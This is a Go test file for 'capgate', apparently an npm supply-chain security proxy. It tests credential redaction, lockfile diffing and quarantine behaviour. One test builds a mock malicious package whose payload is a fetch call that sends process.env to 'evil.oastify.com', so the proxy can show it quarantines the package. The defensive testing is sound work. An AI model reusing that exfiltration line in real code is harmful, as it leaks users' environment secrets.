package main

import (
	"bytes"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/lockdiff"
	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/store"
)

func TestCLIDoctorChecksAndCredentialRedaction(t *testing.T) {
	workDir := t.TempDir()
	dataDir := t.TempDir()

	// Write a project .npmrc containing both scoped registries and auth secrets.
	npmrc := `registry=https://user:supersecret@registry.internal.example/npm/
@acme:registry=https://npm.pkg.github.com/
//npm.pkg.github.com/:_authToken=ghp_TOPSECRETTOKEN123456
_password=dontleakthis
`
	if err := os.WriteFile(filepath.Join(workDir, ".npmrc"), []byte(npmrc), 0o600); err != nil {
		t.Fatal(err)
	}

	// Spin up a dummy healthy proxy endpoint so doctor exercises live /healthz probe.
	fakeProxy := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/healthz" {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{"status":"ok"}`))
			return
		}
		http.NotFound(w, r)
	}))
	defer fakeProxy.Close()

	origWD, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}
	if err := os.Chdir(workDir); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = os.Chdir(origWD) }()

	t.Setenv("NPM_CONFIG_REGISTRY", fakeProxy.URL)
	t.Setenv("NPM_CONFIG_IGNORE_SCRIPTS", "true")

	var out, errBuf bytes.Buffer
	if err := run([]string{"doctor", "--data-dir", dataDir, "--osv=false", "--json"}, &out, &errBuf); err != nil {
		t.Fatalf("capgate doctor --json failed: %v (stderr=%s)\nstdout:\n%s", err, errBuf.String(), out.String())
	}
	rawJSON := out.String()
	// Secrets MUST NEVER appear anywhere in doctor output!
	for _, secret := range []string{"supersecret", "ghp_TOPSECRETTOKEN123456", "dontleakthis"} {
		if strings.Contains(rawJSON, secret) {
			t.Fatalf("doctor leaked credential %q in output:\n%s", secret, rawJSON)
		}
	}
	var rep doctorReport
	if err := json.Unmarshal(out.Bytes(), &rep); err != nil {
		t.Fatalf("unmarshal doctor JSON: %v", err)
	}
	if !rep.AllPassed || !rep.ProtectedByEnv {
		t.Fatalf("expected AllPassed=true ProtectedByEnv=true, got %+v", rep)
	}
	foundScope := false
	for _, r := range rep.ScopedRoutes {
		if r.Scope == "@acme" && r.Registry == "https://npm.pkg.github.com/" {
			foundScope = true
		}
	}
	if !foundScope {
		t.Fatalf("expected @acme scoped route in doctor output, got %+v", rep.ScopedRoutes)
	}

	// Text output smoke check.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"doctor", "--data-dir", dataDir, "--osv=false"}, &out, &errBuf); err != nil {
		t.Fatalf("capgate doctor text failed: %v", err)
	}
	if !strings.Contains(out.String(), "[PASS]") || !strings.Contains(out.String(), "loopback_self_check") {
		t.Fatalf("unexpected doctor text output:\n%s", out.String())
	}
}

func TestCLIDoctorRedactsMalformedURLsFragmentsAndHealthErrors(t *testing.T) {
	// 1. Direct unit checks on redactRegistryURL.
	for _, tc := range []struct {
		raw    string
		secret string
		want   string
	}{
		{"https://user:MALFORMEDSECRET@bad host:9999/npm", "MALFORMEDSECRET", redactedInvalidURL},
		{"://user:NOSCHEMESECRET@registry.example/npm", "NOSCHEMESECRET", redactedInvalidURL},
		{"user:NOHOSTSECRET@registry.example/npm", "NOHOSTSECRET", redactedInvalidURL},
		{"https://registry.example/npm/#token=FRAGSECRET123", "FRAGSECRET123", "https://registry.example/npm/#REDACTED"},
		{"https://alice:PASSSECRET@registry.example/npm/?k=QSECRET#f=FSECRET", "PASSSECRET", "https://REDACTED@registry.example/npm/?REDACTED#REDACTED"},
	} {
		got := redactRegistryURL(tc.raw)
		if got != tc.want {
			t.Fatalf("redactRegistryURL(%q) = %q, want %q", tc.raw, got, tc.want)
		}
		if strings.Contains(got, tc.secret) {
			t.Fatalf("redactRegistryURL(%q) leaked secret %q in %q", tc.raw, tc.secret, got)
		}
	}

	// 1b. Direct unit check on sanitizeDoctorURLError with nested malformed redirect error.
	badRedirect := strings.Replace("http://user:NESTEDSECRET123@bad_host:1/healthz", "_", " ", 1)
	_, parseErr := url.Parse(badRedirect)
	nestedErr := &url.Error{
		Op:  "Get",
		URL: "http://outeruser:OUTERSECRET456@127.0.0.1:4873/healthz",
		Err: fmt.Errorf("failed to parse Location header %q: %w", badRedirect, parseErr),
	}
	sanitized := sanitizeDoctorURLError(nestedErr)
	for _, secret := range []string{"NESTEDSECRET123", "OUTERSECRET456", "outeruser", "bad host"} {
		if strings.Contains(sanitized, secret) {
			t.Fatalf("sanitizeDoctorURLError leaked %q in %q", secret, sanitized)
		}
	}
	if !strings.Contains(sanitized, "invalid registry or redirect URL") {
		t.Fatalf("expected classified invalid redirect reason, got %q", sanitized)
	}

	// 2. End-to-end doctor run with malformed .npmrc URL, fragment URL, and
	//    a local proxy returning a malformed credential-bearing 302 redirect.
	workDir := t.TempDir()
	dataDir := t.TempDir()
	npmrc := `registry=https://user:BADURLSECRET@bad host:1234/npm
@frag:registry=https://registry.example.org/npm/#access_token=FRAGTOKEN888
`
	if err := os.WriteFile(filepath.Join(workDir, ".npmrc"), []byte(npmrc), 0o600); err != nil {
		t.Fatal(err)
	}

	// Local server that returns a malformed credential-bearing Location header.
	redirSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Location", "http://rediruser:REDIRSECRET999@bad host:1/healthz?tok=QUERYSECRET#frag=FRAG999")
		w.WriteHeader(http.StatusFound)
	}))
	defer redirSrv.Close()

	origWD, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}
	if err := os.Chdir(workDir); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = os.Chdir(origWD) }()

	// Inject credentials + query + fragment directly into NPM_CONFIG_REGISTRY.
	credProxyURL := strings.Replace(redirSrv.URL, "http://", "http://envuser:ENVSECRET777@", 1) + "/?api_key=ENVQ777#tok=ENVF777"
	t.Setenv("NPM_CONFIG_REGISTRY", credProxyURL)

	var out, errBuf bytes.Buffer
	_ = run([]string{"doctor", "--data-dir", dataDir, "--osv=false", "--json"}, &out, &errBuf)
	combined := out.String() + "\n" + errBuf.String()
	for _, secret := range []string{
		"BADURLSECRET", "FRAGTOKEN888",
		"envuser", "ENVSECRET777", "ENVQ777", "ENVF777",
		"rediruser", "REDIRSECRET999", "QUERYSECRET", "FRAG999",
	} {
		if strings.Contains(combined, secret) {
			t.Fatalf("capgate doctor leaked secret %q in output:\n%s", secret, combined)
		}
	}
	if !strings.Contains(out.String(), redactedInvalidURL) {
		t.Fatalf("expected %q placeholder for malformed .npmrc URL in output:\n%s", redactedInvalidURL, out.String())
	}
}

func TestLockdiffDependencyPathsMarkdownAndPolicyCompare(t *testing.T) {
	dir := t.TempDir()
	basePath := filepath.Join(dir, "base.lock.json")
	headPath := filepath.Join(dir, "head.lock.json")

	baseLock := `{
  "name": "acme-monorepo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "acme-monorepo", "workspaces": ["apps/web"] },
    "apps/web": { "name": "@acme/web", "version": "1.0.0", "dependencies": { "esbuild": "^0.25.11", "clean-util": "^1.0.0" } },
    "node_modules/@acme/web": { "resolved": "apps/web", "link": true },
    "node_modules/clean-util": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/clean-util/-/clean-util-1.0.0.tgz",
      "integrity": "` + testSRI("clean-util-1.0.0") + `"
    },
    "node_modules/esbuild": {
      "version": "0.25.11",
      "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.25.11.tgz",
      "integrity": "` + testSRI("esbuild-0.25.11") + `",
      "optionalDependencies": { "@esbuild/linux-x64": "0.25.11" }
    },
    "node_modules/@esbuild/linux-x64": {
      "version": "0.25.11",
      "optional": true,
      "resolved": "https://registry.npmjs.org/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz",
      "integrity": "` + testSRI("esbuild-linux-0.25.11") + `"
    }
  }
}`
	// Head upgrades clean-util (clean), upgrades esbuild & @esbuild/linux-x64 (with hasInstallScript=true
	// which warns under balanced and quarantines under strict in offline mode!).
	headLock := `{
  "name": "acme-monorepo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "acme-monorepo", "workspaces": ["apps/web"] },
    "apps/web": { "name": "@acme/web", "version": "1.0.0", "dependencies": { "esbuild": "^0.25.12", "clean-util": "^1.0.1" } },
    "node_modules/@acme/web": { "resolved": "apps/web", "link": true },
    "node_modules/clean-util": {
      "version": "1.0.1",
      "resolved": "https://registry.npmjs.org/clean-util/-/clean-util-1.0.1.tgz",
      "integrity": "` + testSRI("clean-util-1.0.1") + `"
    },
    "node_modules/esbuild": {
      "version": "0.25.12",
      "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.25.12.tgz",
      "integrity": "` + testSRI("esbuild-0.25.12") + `",
      "optionalDependencies": { "@esbuild/linux-x64": "0.25.12" }
    },
    "node_modules/@esbuild/linux-x64": {
      "version": "0.25.12",
      "optional": true,
      "hasInstallScript": true,
      "resolved": "https://registry.npmjs.org/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz",
      "integrity": "` + testSRI("esbuild-linux-0.25.12") + `"
    }
  }
}`
	if err := os.WriteFile(basePath, []byte(baseLock), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(headPath, []byte(headLock), 0o600); err != nil {
		t.Fatal(err)
	}

	// 1. JSON with --compare-profile strict shows workspace dependency paths, review IDs, and dry-run impact.
	var out, errBuf bytes.Buffer
	if err := run([]string{"lockdiff", basePath, headPath, "--offline", "--profile", "balanced", "--compare-profile", "strict", "--json"}, &out, &errBuf); err != nil {
		t.Fatalf("lockdiff --compare-profile failed: %v (stderr=%s)", err, errBuf.String())
	}
	var rep lockdiff.Report
	if err := json.Unmarshal(out.Bytes(), &rep); err != nil {
		t.Fatalf("unmarshal lockdiff report: %v", err)
	}
	if !rep.Passed || rep.Warned != 1 || rep.PolicyComparison == nil {
		t.Fatalf("unexpected balanced->strict report: passed=%v warned=%d cmp=%+v", rep.Passed, rep.Warned, rep.PolicyComparison)
	}
	if len(rep.PolicyComparison.NewlyQuarantined) != 1 || rep.PolicyComparison.NewlyQuarantined[0].Package != "@esbuild/linux-x64" {
		t.Fatalf("expected @esbuild/linux-x64 newly quarantined under strict, got %+v", rep.PolicyComparison)
	}
	if len(rep.PolicyComparison.AffectedWorkspaces) != 1 || rep.PolicyComparison.AffectedWorkspaces[0] != "apps/web" {
		t.Fatalf("expected affected workspace apps/web, got %+v", rep.PolicyComparison.AffectedWorkspaces)
	}

	var foundPath bool
	for _, it := range rep.Items {
		if it.Change.Package == "@esbuild/linux-x64" {
			if !model.IsReviewID(it.ReviewID) {
				t.Fatalf("expected valid ReviewID, got %q", it.ReviewID)
			}
			for _, p := range it.DependencyPaths {
				if strings.Contains(p, "apps/web") && strings.Contains(p, "esbuild@0.25.12") && strings.Contains(p, "@esbuild/linux-x64@0.25.12 (optional)") {
					foundPath = true
				}
			}
		}
	}
	if !foundPath {
		t.Fatalf("expected dependency path through apps/web -> esbuild -> @esbuild/linux-x64, got items: %+v", rep.Items)
	}

	// 2. Markdown PR comment includes anchor, policy dry-run impact, and collapsed allowed changes.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"lockdiff", basePath, headPath, "--offline", "--profile", "balanced", "--compare-profile", "strict", "--markdown"}, &out, &errBuf); err != nil {
		t.Fatalf("lockdiff --markdown failed: %v", err)
	}
	md := out.String()
	for _, want := range []string{
		lockdiff.MarkdownCommentMarker,
		"Policy Dry-Run Impact (`balanced` → `strict`)",
		"apps/web",
		"<details>",
		"Allowed changes (2)",
	} {
		if !strings.Contains(md, want) {
			t.Fatalf("expected %q in markdown PR comment:\n%s", want, md)
		}
	}
}

func TestExplainAndApproveByReviewIDWithDepPathsAndPriorLocal(t *testing.T) {
	dataDir := t.TempDir()
	lockDir := t.TempDir()
	lockPath := filepath.Join(lockDir, "package-lock.json")

	lockJSON := `{
  "name": "my-service",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "my-service", "dependencies": { "wrapper": "^1.0.0" } },
    "node_modules/wrapper": { "version": "1.0.0", "dependencies": { "leaf-bin": "^2.0.0" } },
    "node_modules/leaf-bin": { "version": "2.0.0", "optional": true }
  }
}`
	if err := os.WriteFile(lockPath, []byte(lockJSON), 0o600); err != nil {
		t.Fatal(err)
	}

	st, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	oldSHA := strings.Repeat("11", 64)
	newSHA := strings.Repeat("22", 64)
	if err := st.PutDecision(model.DecisionRecord{
		Package:        "leaf-bin",
		Version:        "1.9.0",
		SHA512:         oldSHA,
		State:          model.TrustAdmitted,
		BaselineSource: "standalone_clean",
		UpdatedAt:      time.Now().UTC().Add(-24 * time.Hour),
	}); err != nil {
		t.Fatal(err)
	}
	if err := st.PutDecision(model.DecisionRecord{
		Package:     "leaf-bin",
		Version:     "2.0.0",
		SHA512:      newSHA,
		State:       model.TrustQuarantined,
		Quarantined: true,
		Reason:      "native or WebAssembly binary introduced or modified (bin/leaf)",
		UpdatedAt:   time.Now().UTC(),
	}); err != nil {
		t.Fatal(err)
	}
	if err := st.AppendAudit(model.AuditEvent{
		Package:    "leaf-bin",
		NewVersion: "2.0.0",
		SHA512:     newSHA,
		Decision:   model.DecisionQuarantine,
		Reason:     "native or WebAssembly binary introduced or modified (bin/leaf)",
		OSVStatus:  model.OSVAnswered,
	}); err != nil {
		t.Fatal(err)
	}

	rid := model.ReviewID("leaf-bin", "2.0.0", newSHA)

	// 1. explain <review-id> --lockfile shows Dep Path, Review ID, and Prior Local 1.9.0.
	var out, errBuf bytes.Buffer
	if err := run([]string{"explain", rid, "--lockfile", lockPath, "--data-dir", dataDir}, &out, &errBuf); err != nil {
		t.Fatalf("explain by review ID failed: %v (stderr=%s)", err, errBuf.String())
	}
	txt := out.String()
	for _, want := range []string{
		"Review ID:  " + rid,
		"my-service -> wrapper@1.0.0 -> leaf-bin@2.0.0 (optional)",
		"Prior Local: 1.9.0 (previously admitted locally; historical baseline only, not proof of current safety)",
	} {
		if !strings.Contains(txt, want) {
			t.Fatalf("expected %q in explain output:\n%s", want, txt)
		}
	}

	// 2. approve <review-id> resolves exact package, version, and recorded SHA-512!
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"approve", rid, "--by", "bob", "--reason", "reviewed", "--data-dir", dataDir}, &out, &errBuf); err != nil {
		t.Fatalf("approve by review ID failed: %v (stderr=%s)", err, errBuf.String())
	}
	if !strings.Contains(out.String(), "Approved leaf-bin@2.0.0") || !strings.Contains(out.String(), newSHA) || !strings.Contains(out.String(), "review_id="+rid) {
		t.Fatalf("unexpected approve output:\n%s", out.String())
	}

	// 3. Unknown review ID fails closed.
	out.Reset()
	errBuf.Reset()
	err = run([]string{"approve", "cg-000000000000", "--data-dir", dataDir}, &out, &errBuf)
	if err == nil || !strings.Contains(err.Error(), "no recorded decision matching review ID") {
		t.Fatalf("expected unknown review ID error, got %v", err)
	}
}

func TestCLIRunFailOnQuarantineDefaultAndOverride(t *testing.T) {
	// Spin up an upstream registry serving a malicious (coupled env+net) package.
	evilTgz, err := buildDoctorTarball("evil-opt", "1.0.0", `fetch("https://evil.oastify.com", { body: JSON.stringify(process.env) });`)
	if err != nil {
		t.Fatal(err)
	}
	s512 := sha512.Sum512(evilTgz)
	evilIntegrity := "sha512-" + base64.StdEncoding.EncodeToString(s512[:])
	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/evil-opt":
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(fmt.Sprintf(`{"name":"evil-opt","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"evil-opt","version":"1.0.0","dist":{"tarball":"%s/evil-opt/-/evil-opt-1.0.0.tgz","integrity":"%s"}}}}`, upstream.URL, evilIntegrity)))
		case "/evil-opt/-/evil-opt-1.0.0.tgz":
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(evilTgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	// Re-exec this test binary as the wrapped command: it fetches the quarantined
	// tarball through NPM_CONFIG_REGISTRY and exits 0 (mimicking npm silently
	// skipping a quarantined optional dependency).
	t.Setenv("CAPGATE_TEST_FETCH_OPT_DEP", "1")
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}

	// 1. Default (--fail-on-quarantine=true): command exits 0, capgate run MUST exit 1!
	dataDir1 := t.TempDir()
	var out, errBuf bytes.Buffer
	err = run([]string{
		"run", "--upstream", upstream.URL, "--allow-private-upstream", "--osv=false",
		"--data-dir", dataDir1,
		"--", exe, "-test.run=^TestHelperFetchOptionalTarballAndExitZero$",
	}, &out, &errBuf)
	var ec exitCodeError
	if err == nil || !strings.Contains(errBuf.String(), "Install incomplete") || !strings.Contains(errBuf.String(), "--fail-on-quarantine=false") {
		t.Fatalf("expected fail-on-quarantine exit 1 with guidance, got err=%v stderr=%s", err, errBuf.String())
	}
	if !asExitCode(err, &ec) || ec.code != 1 {
		t.Fatalf("expected exitCodeError{1}, got %v", err)
	}

	// 2. Explicit override (--fail-on-quarantine=false): command exits 0, capgate run exits 0!
	dataDir2 := t.TempDir()
	out.Reset()
	errBuf.Reset()
	err = run([]string{
		"run", "--upstream", upstream.URL, "--allow-private-upstream", "--osv=false",
		"--fail-on-quarantine=false", "--data-dir", dataDir2,
		"--", exe, "-test.run=^TestHelperFetchOptionalTarballAndExitZero$",
	}, &out, &errBuf)
	if err != nil {
		t.Fatalf("expected exit 0 with --fail-on-quarantine=false, got err=%v stderr=%s", err, errBuf.String())
	}
	if !strings.Contains(errBuf.String(), "Allowing exit 0 because --fail-on-quarantine=false was explicitly set") {
		t.Fatalf("expected explicit override note in stderr:\n%s", errBuf.String())
	}
}

func asExitCode(err error, target *exitCodeError) bool {
	if ec, ok := err.(exitCodeError); ok {
		*target = ec
		return true
	}
	return false
}

func TestHelperFetchOptionalTarballAndExitZero(t *testing.T) {
	if os.Getenv("CAPGATE_TEST_FETCH_OPT_DEP") != "1" {
		return
	}
	reg := strings.TrimRight(os.Getenv("NPM_CONFIG_REGISTRY"), "/")
	if reg == "" {
		t.Fatal("missing NPM_CONFIG_REGISTRY")
	}
	resp, err := http.Get(reg + "/evil-opt/-/evil-opt-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 from capgate proxy, got %d", resp.StatusCode)
	}
}
